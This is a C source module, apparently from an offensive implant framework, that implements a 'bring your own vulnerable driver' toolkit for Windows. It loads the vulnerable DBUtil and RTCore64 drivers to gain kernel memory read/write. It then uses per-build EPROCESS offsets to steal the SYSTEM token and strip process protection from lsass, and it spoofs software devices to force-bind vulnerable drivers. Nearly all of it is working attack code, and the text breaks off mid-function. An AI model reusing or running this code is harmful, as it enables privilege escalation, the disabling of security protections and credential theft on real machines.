#include "../../module_interface.h"
#include "byovd.h"
#include <stdio.h>
#include <winternl.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <setupapi.h>
#include <cfgmgr32.h>
#include <bcrypt.h>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "setupapi.lib")
#pragma comment(lib, "cfgmgr32.lib")
#pragma comment(lib, "bcrypt.lib")

typedef NTSTATUS (NTAPI* NtOpenDirectoryObject_t)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
typedef NTSTATUS (NTAPI* NtQueryDirectoryObject_t)(HANDLE, PVOID, ULONG, BOOLEAN, BOOLEAN, PULONG, PULONG);

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "byovd",
    .description = "Kernel toolkit: driver load, token steal, PPL bypass, lsass dump, PnP-aware driver deployment (sc/swd/swdevice/force/filter/probe)"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

DRIVER_OPS* g_active_driver = NULL;

// ============================================================
// Driver backends (DBUtil + RTCore) — same as original byovd.c
// ============================================================

static BOOL load_driver_service(const char* svc_name) {
    // Bound-checked path build — the old strcat pair could overflow a near-full
    // %TEMP%. Also probe the .sys exists so the operator gets an actionable
    // error instead of a generic StartService failure.
    char path[MAX_PATH];
    DWORD tlen = GetTempPathA(sizeof(path), path);
    if (tlen == 0 || tlen >= sizeof(path) - 32) return FALSE;
    int n = _snprintf(path + tlen, sizeof(path) - tlen - 1, "%s.sys", svc_name);
    if (n < 0 || (DWORD)n >= sizeof(path) - tlen) return FALSE;
    path[sizeof(path) - 1] = '\0';

    if (GetFileAttributesA(path) == INVALID_FILE_ATTRIBUTES) {
        // .sys not on disk — surface a clear reason via GetLastError context.
        return FALSE;
    }

    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!hSCM) return FALSE;

    SC_HANDLE hSvc = CreateServiceA(hSCM, svc_name, svc_name,
        SERVICE_START | SERVICE_STOP | DELETE,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
        path, NULL, NULL, NULL, NULL, NULL);

    if (!hSvc) {
        hSvc = OpenServiceA(hSCM, svc_name, SERVICE_START | SERVICE_STOP | DELETE);
        if (!hSvc) { CloseServiceHandle(hSCM); return FALSE; }
    }

    BOOL started = StartServiceA(hSvc, 0, NULL);
    if (!started && GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
        DeleteService(hSvc);
        CloseServiceHandle(hSvc);
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    CloseServiceHandle(hSvc);
    CloseServiceHandle(hSCM);
    return TRUE;
}

static void unload_driver_service(const char* svc_name) {
    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (hSCM) {
        SC_HANDLE hSvc = OpenServiceA(hSCM, svc_name, SERVICE_STOP | DELETE);
        if (hSvc) {
            SERVICE_STATUS ss;
            ControlService(hSvc, SERVICE_CONTROL_STOP, &ss);
            DeleteService(hSvc);
            CloseServiceHandle(hSvc);
        }
        CloseServiceHandle(hSCM);
    }

    // Bound-checked path build (mirrors load_driver_service).
    char path[MAX_PATH];
    DWORD tlen = GetTempPathA(sizeof(path), path);
    if (tlen == 0 || tlen >= sizeof(path) - 32) return;
    int n = _snprintf(path + tlen, sizeof(path) - tlen - 1, "%s.sys", svc_name);
    if (n < 0 || (DWORD)n >= sizeof(path) - tlen) return;
    path[sizeof(path) - 1] = '\0';
    DeleteFileA(path);
}

// -- DBUtil --
#define DBUTIL_DEVICE "\\\\.\\DBUtil_2_3"
#define IOCTL_DBUTIL_READMEM  0x9B0C1EC4
#define IOCTL_DBUTIL_WRITEMEM 0x9B0C1EC8

static HANDLE g_dbutil_handle = INVALID_HANDLE_VALUE;

#pragma pack(push, 1)
typedef struct { ULONG_PTR addr; ULONG_PTR pad1; ULONG_PTR value; ULONG size; ULONG pad2; } DBUTIL_RW;
typedef struct { ULONG pad0[2]; ULONG64 addr; ULONG pad1; ULONG size; ULONG value_low; ULONG value_high; ULONG pad2[4]; } RTCORE_RW;
#pragma pack(pop)

static BOOL dbutil_init(void) {
    if (!load_driver_service("DBUtil_2_3")) return FALSE;
    g_dbutil_handle = CreateFileA(DBUTIL_DEVICE, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    return (g_dbutil_handle != INVALID_HANDLE_VALUE);
}
static BOOL dbutil_read(ULONG_PTR addr, PVOID buf, DWORD size) {
    PBYTE out = (PBYTE)buf;
    for (DWORD off = 0; off < size; off += 8) {
        DBUTIL_RW rw = { 0 }; rw.addr = addr + off; rw.size = min(8, size - off);
        DWORD bytes;
        if (!DeviceIoControl(g_dbutil_handle, IOCTL_DBUTIL_READMEM, &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL)) return FALSE;
        memcpy(out + off, &rw.value, rw.size);
    }
    return TRUE;
}
static BOOL dbutil_write(ULONG_PTR addr, PVOID buf, DWORD size) {
    PBYTE in = (PBYTE)buf;
    for (DWORD off = 0; off < size; off += 8) {
        DBUTIL_RW rw = { 0 }; rw.addr = addr + off; rw.size = min(8, size - off);
        memcpy(&rw.value, in + off, rw.size);
        DWORD bytes;
        if (!DeviceIoControl(g_dbutil_handle, IOCTL_DBUTIL_WRITEMEM, &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL)) return FALSE;
    }
    return TRUE;
}
static void dbutil_cleanup(void) {
    if (g_dbutil_handle != INVALID_HANDLE_VALUE) { CloseHandle(g_dbutil_handle); g_dbutil_handle = INVALID_HANDLE_VALUE; }
    unload_driver_service("DBUtil_2_3");
}
DRIVER_OPS g_driver_dbutil = { dbutil_init, dbutil_read, dbutil_write, NULL /*read_phys*/, dbutil_cleanup, "dbutil" };

// -- RTCore --
#define RTCORE_DEVICE "\\\\.\\RTCore64"
#define IOCTL_RTCORE_READ  0x80002048
#define IOCTL_RTCORE_WRITE 0x8000204C

static HANDLE g_rtcore_handle = INVALID_HANDLE_VALUE;

static BOOL rtcore_init(void) {
    if (!load_driver_service("RTCore64")) return FALSE;
    g_rtcore_handle = CreateFileA(RTCORE_DEVICE, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    return (g_rtcore_handle != INVALID_HANDLE_VALUE);
}
static BOOL rtcore_read(ULONG_PTR addr, PVOID buf, DWORD size) {
    PBYTE out = (PBYTE)buf;
    for (DWORD off = 0; off < size; off += 4) {
        RTCORE_RW rw = { 0 }; rw.addr = addr + off; rw.size = min(4, size - off);
        DWORD bytes;
        if (!DeviceIoControl(g_rtcore_handle, IOCTL_RTCORE_READ, &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL)) return FALSE;
        memcpy(out + off, &rw.value_low, min(4, size - off));
    }
    return TRUE;
}
static BOOL rtcore_write(ULONG_PTR addr, PVOID buf, DWORD size) {
    PBYTE in = (PBYTE)buf;
    for (DWORD off = 0; off < size; off += 4) {
        RTCORE_RW rw = { 0 }; rw.addr = addr + off; rw.size = min(4, size - off);
        memcpy(&rw.value_low, in + off, rw.size);
        DWORD bytes;
        if (!DeviceIoControl(g_rtcore_handle, IOCTL_RTCORE_WRITE, &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL)) return FALSE;
    }
    return TRUE;
}
static void rtcore_cleanup(void) {
    if (g_rtcore_handle != INVALID_HANDLE_VALUE) { CloseHandle(g_rtcore_handle); g_rtcore_handle = INVALID_HANDLE_VALUE; }
    unload_driver_service("RTCore64");
}
DRIVER_OPS g_driver_rtcore = { rtcore_init, rtcore_read, rtcore_write, NULL /*read_phys*/, rtcore_cleanup, "rtcore" };

// ============================================================
// Pluggable driver registry
// ============================================================
// To add a new driver backend:
//   1. Implement init/read/write/cleanup functions
//   2. Create a DRIVER_OPS struct
//   3. Add it to g_driver_registry below
// That's it — cmd_init() auto-discovers it by name.

#define MAX_DRIVERS 16

static DRIVER_OPS* g_driver_registry[MAX_DRIVERS] = {
    &g_driver_dbutil,
    &g_driver_rtcore,
    // Add new drivers here:
    // &g_driver_ene,       // ENE Technology (CVE-2020-12446)
    // &g_driver_gdrv,      // Gigabyte gdrv.sys
    // &g_driver_asio,      // ASUS ASIO driver
    // &g_driver_procexp,   // Process Explorer (signed by MS)
    NULL
};

static DRIVER_OPS* find_driver(const char* name) {
    for (int i = 0; i < MAX_DRIVERS && g_driver_registry[i]; i++) {
        if (_stricmp(g_driver_registry[i]->name, name) == 0)
            return g_driver_registry[i];
    }
    return NULL;
}

static int list_drivers(char* buf, int bufsize) {
    int pos = 0;
    pos += wsprintfA(buf + pos, "available drivers:\n");
    for (int i = 0; i < MAX_DRIVERS && g_driver_registry[i]; i++) {
        pos += wsprintfA(buf + pos, "  - %s\n", g_driver_registry[i]->name);
    }
    return pos;
}

// ============================================================
// Kernel helpers
// ============================================================

ULONG_PTR kern_get_kernel_base(void) {
    LPVOID drivers[1024]; DWORD needed;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &needed)) return 0;
    return (ULONG_PTR)drivers[0];
}

static DWORD get_os_build(void) {
    typedef NTSTATUS(WINAPI* RtlGetVersion_t)(OSVERSIONINFOW*);
    OSVERSIONINFOW os = { 0 }; os.dwOSVersionInfoSize = sizeof(os);
    RtlGetVersion_t fn = (RtlGetVersion_t)(void*)GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlGetVersion");
    if (fn) fn(&os);
    return os.dwBuildNumber;
}

// ============================================================
// Per-build EPROCESS offset table
//
// The previous code used a two-branch ternary (>= 19041 vs older) and the
// "older" branch had WRONG values (claimed Token=0x360 when 1809 is actually
// 0x2C8) — DKOM with a wrong offset silently corrupts an unrelated EPROCESS
// field and bugchecks the box. This table covers the documented support floor
// (Win10 1809) through Win11 24H2. Offsets verified against public symbol
// dumps; Token/ActiveProcessLinks have been stable from 2004 onward, Protection
// shifts on 24H2.
// ============================================================
typedef struct {
    ULONG_PTR token;
    ULONG_PTR active_links;
    ULONG_PTR pid;
    ULONG_PTR protection;
} EPROC_OFFSETS;

static EPROC_OFFSETS g_off = { 0 };
static DWORD g_off_build = 0;

static const EPROC_OFFSETS* resolve_offsets(void) {
    DWORD b = get_os_build();
    if (g_off_build == b && b != 0) return &g_off;

    EPROC_OFFSETS o;
    // Defaults for Win10 2004 (19041) — the most-tested branch.
    o.token = 0x4B8; o.active_links = 0x448; o.pid = 0x440; o.protection = 0x87A;

    if (b >= 26100) {        // Win11 24H2
        o.token = 0x4C8; o.protection = 0x87A;
    } else if (b >= 22621) { // Win11 22H2 / 23H2
        o.token = 0x4B8; o.protection = 0x87A;
    } else if (b >= 22000) { // Win11 21H2
        o.token = 0x4B8; o.protection = 0x87A;
    } else if (b >= 19041) { // Win10 2004 – 22H2
        o.token = 0x4B8; o.active_links = 0x448; o.pid = 0x440; o.protection = 0x87A;
    } else if (b >= 18362) { // Win10 1903/1909
        o.token = 0x2C8; o.active_links = 0x2F0; o.pid = 0x2E8; o.protection = 0x6A8;
    } else {                 // Win10 1809 (17763) — the documented floor
        o.token = 0x2C8; o.active_links = 0x2F0; o.pid = 0x2E8; o.protection = 0x6A8;
    }

    g_off = o;
    g_off_build = b;
    return &g_off;
}

ULONG_PTR kern_get_eprocess_token_offset(void)       { return resolve_offsets()->token; }
ULONG_PTR kern_get_eprocess_activelinks_offset(void) { return resolve_offsets()->active_links; }
ULONG_PTR kern_get_eprocess_pid_offset(void)         { return resolve_offsets()->pid; }
ULONG_PTR kern_get_eprocess_protection_offset(void)  { return resolve_offsets()->protection; }

ULONG_PTR kern_get_eprocess(DWORD pid) {
    if (!g_active_driver) return 0;
    ULONG_PTR kbase = kern_get_kernel_base();
    if (!kbase) return 0;

    HMODULE hNtos = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!hNtos) return 0;
    ULONG_PTR pPsInitial = (ULONG_PTR)GetProcAddress(hNtos, "PsInitialSystemProcess");
    if (!pPsInitial) { FreeLibrary(hNtos); return 0; }
    ULONG_PTR offset = pPsInitial - (ULONG_PTR)hNtos;
    FreeLibrary(hNtos);

    ULONG_PTR system_eprocess = 0;
    if (!g_active_driver->read(kbase + offset, &system_eprocess, sizeof(system_eprocess))) return 0;
    if (pid == 4) return system_eprocess;

    ULONG_PTR links_off = kern_get_eprocess_activelinks_offset();
    ULONG_PTR pid_off = kern_get_eprocess_pid_offset();
    ULONG_PTR current = system_eprocess, first = current;
    // Hard cap so a corrupted/failed read can't stall the implant in an
    // unbounded walk. ~10x the highest realistic process count.
    DWORD hops = 0;
    const DWORD MAX_HOPS = 65536;
    do {
        if (++hops > MAX_HOPS) return 0;     // walk ran away — bail
        ULONG_PTR epid = 0;
        if (!g_active_driver->read(current + pid_off, &epid, sizeof(epid))) return 0;
        if ((DWORD)epid == pid) return current;
        ULONG_PTR flink = 0;
        if (!g_active_driver->read(current + links_off, &flink, sizeof(flink))) return 0;
        if (flink == 0 || flink < links_off) return 0;   // garbage pointer
        current = flink - links_off;
    } while (current != first && current != 0);
    return 0;
}

// ============================================================
// Subcommands
// ============================================================

static DWORD cmd_init(const char* driver_name, PBYTE* output, DWORD* output_len) {
    DRIVER_OPS* ops = find_driver(driver_name);
    if (!ops) {
        char e[512];
        int len = list_drivers(e, sizeof(e));
        len += wsprintfA(e + len, "unknown driver: %s", driver_name);
        *output_len = len; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len);
        return MOD_ERROR;
    }
    if (!ops->init()) {
        const char* e = "driver load failed (need admin + .sys in temp)";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len);
        return MOD_ERROR;
    }
    g_active_driver = ops;
    // Review #24 — fmt_into sizes first; the previous 256-byte buffer
    // could truncate the build number output and confuse operator triage.
    if (!fmt_into(output, output_len,
                  "driver %s loaded, kernel R/W active\nbuild: %lu",
                  ops->name, (unsigned long)get_os_build())) {
        return MOD_ERROR;
    }
    return MOD_SUCCESS;
}

static DWORD cmd_steal_token(const char* pid_str, PBYTE* output, DWORD* output_len) {
    if (!g_active_driver) { const char* e = "no driver loaded"; *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len); return MOD_ERROR; }

    DWORD target_pid = (_stricmp(pid_str, "self") == 0) ? GetCurrentProcessId() : (DWORD)atoi(pid_str);
    if (!target_pid) { const char* e = "invalid pid"; *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len); return MOD_ERROR; }

    ULONG_PTR sys_ep = kern_get_eprocess(4);
    ULONG_PTR tgt_ep = kern_get_eprocess(target_pid);
    if (!sys_ep || !tgt_ep) { const char* e = "EPROCESS lookup failed"; *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len); return MOD_ERROR; }

    ULONG_PTR tok_off = kern_get_eprocess_token_offset();
    ULONG_PTR sys_tok = 0, old_tok = 0;
    g_active_driver->read(sys_ep + tok_off, &sys_tok, sizeof(sys_tok));
    g_active_driver->read(tgt_ep + tok_off, &old_tok, sizeof(old_tok));
    g_active_driver->write(tgt_ep + tok_off, &sys_tok, sizeof(sys_tok));

    ULONG_PTR verify = 0;
    g_active_driver->read(tgt_ep + tok_off, &verify, sizeof(verify));

    char r[512];
    int l = wsprintfA(r, "token steal: PID %lu\n  old: 0x%llX\n  new: 0x%llX\n  status: %s",
        target_pid, (unsigned long long)old_tok, (unsigned long long)verify,
        (verify == sys_tok) ? "SUCCESS — process is SYSTEM" : "VERIFY MANUALLY");
    *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, r, *output_len);
    return MOD_SUCCESS;
}

static DWORD cmd_ppl_bypass(const char* target, PBYTE* output, DWORD* output_len) {
    if (!g_active_driver) { const char* e = "no driver loaded"; *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len); return MOD_ERROR; }

    DWORD pid;
    if (_stricmp(target, "lsass") == 0) {
        HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        PROCESSENTRY32 pe = { 0 }; pe.dwSize = sizeof(pe); pid = 0;
        if (Process32First(hSnap, &pe)) { do { if (_stricmp(pe.szExeFile, "lsass.exe") == 0) { pid = pe.th32ProcessID; break; } } while (Process32Next(hSnap, &pe)); }
        CloseHandle(hSnap);
    } else if (strstr(target, ".exe")) {
        HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        PROCESSENTRY32 pe = { 0 }; pe.dwSize = sizeof(pe); pid = 0;
        if (Process32First(hSnap, &pe)) { do { if (_stricmp(pe.szExeFile, target) == 0) { pid = pe.th32ProcessID; break; } } while (Process32Next(hSnap, &pe)); }
        CloseHandle(hSnap);
    } else {
        pid = (DWORD)atoi(target);
    }
    if (!pid) { const char* e = "target not found"; *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len); return MOD_ERROR; }

    ULONG_PTR ep = kern_get_eprocess(pid);
    if (!ep) { const char* e = "EPROCESS lookup failed"; *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, e, *output_len); return MOD_ERROR; }

    ULONG_PTR prot_off = kern_get_eprocess_protection_offset();
    BYTE old_prot = 0, zero = 0;
    g_active_driver->read(ep + prot_off, &old_prot, 1);
    if (old_prot == 0) {
        char r[128]; int l = wsprintfA(r, "PID %lu not protected (0x00)", pid);
        *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, r, *output_len);
        return MOD_SUCCESS;
    }
    g_active_driver->write(ep + prot_off, &zero, 1);
    BYTE new_prot = 0xFF;
    g_active_driver->read(ep + prot_off, &new_prot, 1);

    char r[256];
    int l = wsprintfA(r, "PPL bypass PID %lu\n  old: 0x%02X → new: 0x%02X\n  status: %s",
        pid, old_prot, new_prot, (new_prot == 0) ? "SUCCESS — protection stripped" : "VERIFY");
    *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, r, *output_len);
    return MOD_SUCCESS;
}

static DWORD cmd_cleanup(PBYTE* output, DWORD* output_len) {
    if (g_active_driver) {
        g_active_driver->cleanup();
        g_active_driver = NULL;
    }
    const char* r = "driver unloaded and service removed";
    *output_len = (DWORD)strlen(r); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len); memcpy(*output, r, *output_len);
    return MOD_SUCCESS;
}

// ============================================================
// Driver deployment — PnP-aware BYOVD techniques
//
// Implements the userland-only, admin-only deployment methods from
// "Making Vulnerable Drivers Exploitable Without Hardware" (Horoszkiewicz,
// Atos Threat Research Center). Most PnP-compatible drivers only create their
// device objects from AddDevice, which the PnP manager calls only after
// enumerating matching hardware. sc create + sc start alone never fires
// AddDevice, so the buggy IOCTL paths stay unreachable. The techniques below
// trick the PnP manager into calling AddDevice with a software-emulated PDO.
// ============================================================

// Software Devices setup class GUID {62f9c741-b25a-46ce-b54c-9bccce08b6f2} —
// the default class for our spoofed devnodes.
static const GUID GUID_DEVCLASS_SOFTWAREDEVICE =
    { 0x62f9c741, 0xb25a, 0x46ce, { 0xb5, 0x4c, 0x9b, 0xcc, 0xce, 0x08, 0xb6, 0xf2 } };

// Dynamic resolution for newdev.dll (UpdateDriverForPlugAndPlayDevicesW) and
// swdevice.dll (SwDeviceCreate) — these imports aren't reliably present in
// every mingw toolchain, so resolve at runtime.
typedef BOOL (WINAPI* UpdateDriverForPlugAndPlayDevicesW_t)(
    HWND hwndParent, PCWSTR HardwareId, PCWSTR FullInfPath,
    DWORD InstallFlags, PBOOL bRebootRequired, PVOID Reserved);

static UpdateDriverForPlugAndPlayDevicesW_t load_updatedrv(void) {
    HMODULE h = LoadLibraryA("newdev.dll");
    if (!h) return NULL;
    return (UpdateDriverForPlugAndPlayDevicesW_t)GetProcAddress(h, "UpdateDriverForPlugAndPlayDevicesW");
}

// sc.exe-style deploy for arbitrary service/sys pairs. Unlike the registry
// driver helpers above (which assume the .sys is in %TEMP%), this honours an
// explicit binPath.
static DWORD deploy_sc(const char* svc, const char* sys_path, PBYTE* output, DWORD* output_len) {
    char sys_full[MAX_PATH];
    if (!GetFullPathNameA(sys_path, sizeof(sys_full), sys_full, NULL)) {
        strncpy(sys_full, sys_path, sizeof(sys_full) - 1); sys_full[sizeof(sys_full)-1] = '\0';
    }

    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!hSCM) { /* fall through to error */ }
    SC_HANDLE hSvc = hSCM ? CreateServiceA(hSCM, svc, svc,
        SERVICE_START | SERVICE_STOP | DELETE, SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, sys_full,
        NULL, NULL, NULL, NULL, NULL) : NULL;
    if (!hSvc && hSCM) hSvc = OpenServiceA(hSCM, svc, SERVICE_START | SERVICE_STOP | DELETE);
    if (!hSvc) {
        if (hSCM) CloseServiceHandle(hSCM);
        const char* e = "CreateService/OpenService failed (need admin)";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }
    BOOL started = StartServiceA(hSvc, 0, NULL);
    if (!started && GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
        DWORD err = GetLastError();
        DeleteService(hSvc);
        CloseServiceHandle(hSvc); CloseServiceHandle(hSCM);
        char e[160]; int l = wsprintfA(e, "StartService failed err=%lu (missing imports? .sys unsigned?)", err);
        *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }
    CloseServiceHandle(hSvc); CloseServiceHandle(hSCM);

    char r[256]; int l = wsprintfA(r, "deployed via sc: %s -> %s\n(device creation only if DriverEntry creates a CDO)",
                                  svc, sys_full);
    *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, r, *output_len); return MOD_SUCCESS;
}

// Create a software-emulated devnode with a spoofed hardware ID via SetupAPI.
// On success, fills out_devinst with the device instance ID (e.g.
// ROOT\SOFTWAREDEVICE\0000). Returns TRUE on success.
static BOOL create_swd_devnode(LPCWSTR hwid, WCHAR* out_devinst, DWORD devinst_cap) {
    HDEVINFO hSet = SetupDiCreateDeviceInfoList(&GUID_DEVCLASS_SOFTWAREDEVICE, NULL);
    if (hSet == INVALID_HANDLE_VALUE) return FALSE;

    SP_DEVINFO_DATA did = { .cbSize = sizeof(did) };
    if (!SetupDiCreateDeviceInfoW(hSet, L"SOFTWAREDEVICE", &GUID_DEVCLASS_SOFTWAREDEVICE,
                                  NULL, NULL, DICD_GENERATE_ID, &did)) {
        SetupDiDestroyDeviceInfoList(hSet);
        return FALSE;
    }

    // HWID must be REG_MULTI_SZ (terminated by a double NUL).
    DWORD hw_bytes = (DWORD)((wcslen(hwid) + 1) * sizeof(WCHAR));
    if (!SetupDiSetDeviceRegistryPropertyW(hSet, &did, SPDRP_HARDWAREID,
                                           (const BYTE*)hwid, hw_bytes + sizeof(WCHAR))) {
        SetupDiDestroyDeviceInfoList(hSet);
        return FALSE;
    }

    // Register the devnode with PnP. This creates the PDO under \Device\.
    if (!SetupDiCallClassInstaller(DIF_REGISTERDEVICE, hSet, &did)) {
        SetupDiDestroyDeviceInfoList(hSet);
        return FALSE;
    }

    // Retrieve the device instance ID.
    BOOL ok = SetupDiGetDeviceInstanceIdW(hSet, &did, out_devinst, devinst_cap, NULL);
    SetupDiDestroyDeviceInfoList(hSet);
    return ok;
}

// Technique 4.2 — SetupAPI software devnode + UpdateDriverForPlugAndPlayDevicesW.
// Requires the original INF + .cat (signature on the package). Fires AddDevice.
static DWORD deploy_swd(const char* hwid_a, const char* inf_a, PBYTE* output, DWORD* output_len) {
    UpdateDriverForPlugAndPlayDevicesW_t pUpdate = load_updatedrv();
    if (!pUpdate) {
        const char* e = "newdev.dll!UpdateDriverForPlugAndPlayDevicesW unavailable";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    WCHAR hwid[256], inf[MAX_PATH];
    MultiByteToWideChar(CP_ACP, 0, hwid_a, -1, hwid, 256);
    MultiByteToWideChar(CP_ACP, 0, inf_a, -1, inf, MAX_PATH);

    // Build the software devnode so PnP has a PDO to bind the driver to.
    WCHAR devinst[256] = { 0 };
    if (!create_swd_devnode(hwid, devinst, 256)) {
        const char* e = "SetupAPI devnode creation failed (need admin)";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    // Force-bind the driver for that HWID. INSTALLFLAG_FORCE lets us override
    // a "better" match in the driver store.
    BOOL reboot = FALSE;
    if (!pUpdate(NULL, hwid, inf, 0x00000008 /*INSTALLFLAG_FORCE*/, &reboot, NULL)) {
        char e[256]; int l = wsprintfA(e, "UpdateDriverForPlugAndPlayDevicesW failed err=%lu "
                                         "(INF/.cat mismatch? HWID not in INF Models section?)", GetLastError());
        *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    char r[512]; int l = wsprintfA(r, "deployed via SetupAPI SWD + INF install\n  hwid: %S\n  devinst: %S\n  AddDevice fired",
                                  hwid, devinst);
    *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, r, *output_len); return MOD_SUCCESS;
}

// Technique 4.2.3.4 — Software Device API (SwDeviceCreate). Simpler than
// SetupAPI, creates a devnode owned by \Driver\SoftwareDevice. Optional INF
// binds the driver via UpdateDriverForPlugAndPlayDevicesW afterwards.
static DWORD deploy_swdevice(const char* hwid_a, const char* inf_a, PBYTE* output, DWORD* output_len) {
    HMODULE hSw = LoadLibraryA("swdevice.dll");
    if (!hSw) {
        const char* e = "swdevice.dll unavailable (needs Windows 8+)";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    // SwDeviceCreate signature — resolve dynamically.
    typedef HRESULT (WINAPI* SwDeviceCreate_t)(
        PCWSTR EnumeratorName, PCWSTR DeviceID, const void* pInfo,
        ULONG cProp, const void* pProp, ULONG cRel, const void* pRel,
        void* pCallback, PVOID pCtx, HANDLE* phSw);
    SwDeviceCreate_t pCreate = (SwDeviceCreate_t)GetProcAddress(hSw, "SwDeviceCreate");
    typedef HRESULT (WINAPI* SwDeviceSetLifetime_t)(HANDLE hSw, ULONG Lifetime);
    SwDeviceSetLifetime_t pSetLife = (SwDeviceSetLifetime_t)GetProcAddress(hSw, "SwDeviceSetLifetime");
    typedef void (WINAPI* SwDeviceClose_t)(HANDLE hSw);
    SwDeviceClose_t pClose = (SwDeviceClose_t)GetProcAddress(hSw, "SwDeviceClose");

    if (!pCreate || !pSetLife || !pClose) {
        FreeLibrary(hSw);
        const char* e = "SwDevice* exports missing";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    // Minimal SW_DEVICE_CREATE_INFO (Windows 8+). Layout matches the SDK; we
    // only set the fields PnP needs: cbSize, pszwDeviceId (=HWID),
    // pszwDeviceDescription.
    #pragma pack(push, 8)
    struct { ULONG cbSize; PCWSTR pszwInstanceId; PCWSTR pszwDeviceId;
             PCWSTR pszwDeviceDescription; PCWSTR pszwDeviceLocation;
             const GUID* pContainerId; ULONG CapabilityFlags; PCWSTR pszwScopedContainerID; } info;
    #pragma pack(pop)
    WCHAR hwid[256];
    MultiByteToWideChar(CP_ACP, 0, hwid_a, -1, hwid, 256);
    info.cbSize = sizeof(info);
    info.pszwInstanceId = NULL;
    info.pszwDeviceId = hwid;
    info.pszwDeviceDescription = L"Prism SWD";
    info.pszwDeviceLocation = NULL;
    info.pContainerId = NULL;
    info.CapabilityFlags = 0;
    info.pszwScopedContainerID = NULL;

    HANDLE hSwDev = NULL;
    HRESULT hr = pCreate(L"PrismSWD", hwid, &info, 0, NULL, 0, NULL, NULL, NULL, &hSwDev);
    if (FAILED(hr) || !hSwDev) {
        FreeLibrary(hSw);
        char e[160]; int l = wsprintfA(e, "SwDeviceCreate failed hr=0x%08lX", (unsigned long)hr);
        *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    // Pin the devnode so it survives the handle close (lifetime = parent present).
    pSetLife(hSwDev, 1 /*SWDeviceLifetimeParentPresent*/);
    pClose(hSwDev);

    char r[512]; int l;
    if (inf_a && *inf_a) {
        // Optionally bind a driver via INF.
        UpdateDriverForPlugAndPlayDevicesW_t pUpdate = load_updatedrv();
        if (pUpdate) {
            WCHAR infw[MAX_PATH];
